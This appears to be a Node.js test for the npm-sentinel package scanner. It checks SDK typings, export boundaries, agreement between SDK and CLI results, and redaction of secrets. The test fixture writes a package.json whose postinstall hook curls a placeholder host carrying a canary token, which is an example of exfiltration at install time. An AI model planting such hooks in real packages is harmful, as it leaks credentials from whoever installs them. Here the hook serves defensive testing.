import assert from 'node:assert/strict';
import { mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { spawnSync } from 'node:child_process';
import { join } from 'node:path';

const consumer = join(process.cwd(), '.sdk-consumer-check.mts');
const workspace = await mkdtemp('/private/tmp/npm-sentinel-sdk-package-');
try {
  await writeFile(consumer, `import { createSentinel, SentinelError, type CanonicalReport, type ExpectedIntegrityMetadata } from 'npm-sentinel';\n` +
    `const sdk = createSentinel({ workspaceRoot: '/tmp' });\n` +
    `const version: string = sdk.getVersion();\n` +
    `const analyze: (input: { path: string }) => Promise<CanonicalReport> = (input) => sdk.scanPackage(input);\n` +
    `const integrity: ExpectedIntegrityMetadata | undefined = undefined;\n` +
    `const caught: SentinelError | undefined = undefined;\n` +
    `void version; void caught; void analyze; void integrity;\n`);
  const typecheck = spawnSync('pnpm', ['exec','tsc','--ignoreConfig','--noEmit','--strict','--target','ES2022','--module','NodeNext','--moduleResolution','NodeNext',consumer], { encoding: 'utf8' });
  if (typecheck.status !== 0) throw new Error(`External TypeScript consumer check failed: ${typecheck.stderr || typecheck.stdout}`);

  const importCheck = spawnSync(process.execPath, ['--input-type=module','-e','await import("npm-sentinel")'], { encoding: 'utf8' });
  assert.equal(importCheck.status, 0, importCheck.stderr);
  assert.equal(importCheck.stdout, '', 'SDK import produced unexpected stdout');
  assert.equal(importCheck.stderr, '', 'SDK import produced unexpected stderr');
  const protectedSubpath = spawnSync(process.execPath, ['--input-type=module','-e','try { await import("npm-sentinel/src/cli.js"); process.exitCode = 1; } catch (error) { if (error.code !== "ERR_PACKAGE_PATH_NOT_EXPORTED") process.exitCode = 2; }'], { encoding: 'utf8' });
  assert.equal(protectedSubpath.status, 0, protectedSubpath.stderr);

  const packagePath = join(workspace, 'package.json'); const reportPath = join(workspace, 'cli-report.json');
  await writeFile(packagePath, JSON.stringify({ scripts: { postinstall: 'curl https://example.invalid/x token=SDK_PACKAGE_CANARY' } }));
  const sdkModule = await import('npm-sentinel');
  const sdk = sdkModule.createSentinel({ workspaceRoot: workspace });
  const sdkReport = await sdk.scanPackage({ path: 'package.json' });
  const cli = spawnSync(process.execPath, [join(process.cwd(), 'dist/cli.js'), packagePath, '--format','json','--output',reportPath], { encoding: 'utf8' });
  assert.equal(cli.status, 0, cli.stderr);
  const cliReport = JSON.parse(await readFile(reportPath, 'utf8'));
  assert.equal(sdkReport.analysisMode, cliReport.analysisMode);
  assert.equal(sdkReport.riskAssessment.finalScore, cliReport.riskAssessment.finalScore);
  assert.deepEqual(sdkReport.baseFindings.map((item) => item.ruleId), cliReport.baseFindings.map((item) => item.ruleId));
  assert.equal(JSON.stringify(sdkReport).includes('SDK_PACKAGE_CANARY'), false);
  assert.equal((await readFile(reportPath, 'utf8')).includes('SDK_PACKAGE_CANARY'), false);
  const version = spawnSync(process.execPath, [join(process.cwd(), 'dist/cli.js'), '--version'], { encoding: 'utf8' });
  assert.equal(version.status, 0); assert.equal(version.stdout.trim(), 'npm-sentinel v1.1.0');
  console.log('SDK package import, declarations, exports, CLI parity and no-side-effect checks passed.');
} finally {
  await rm(consumer, { force: true });
  await rm(workspace, { recursive: true, force: true });
}
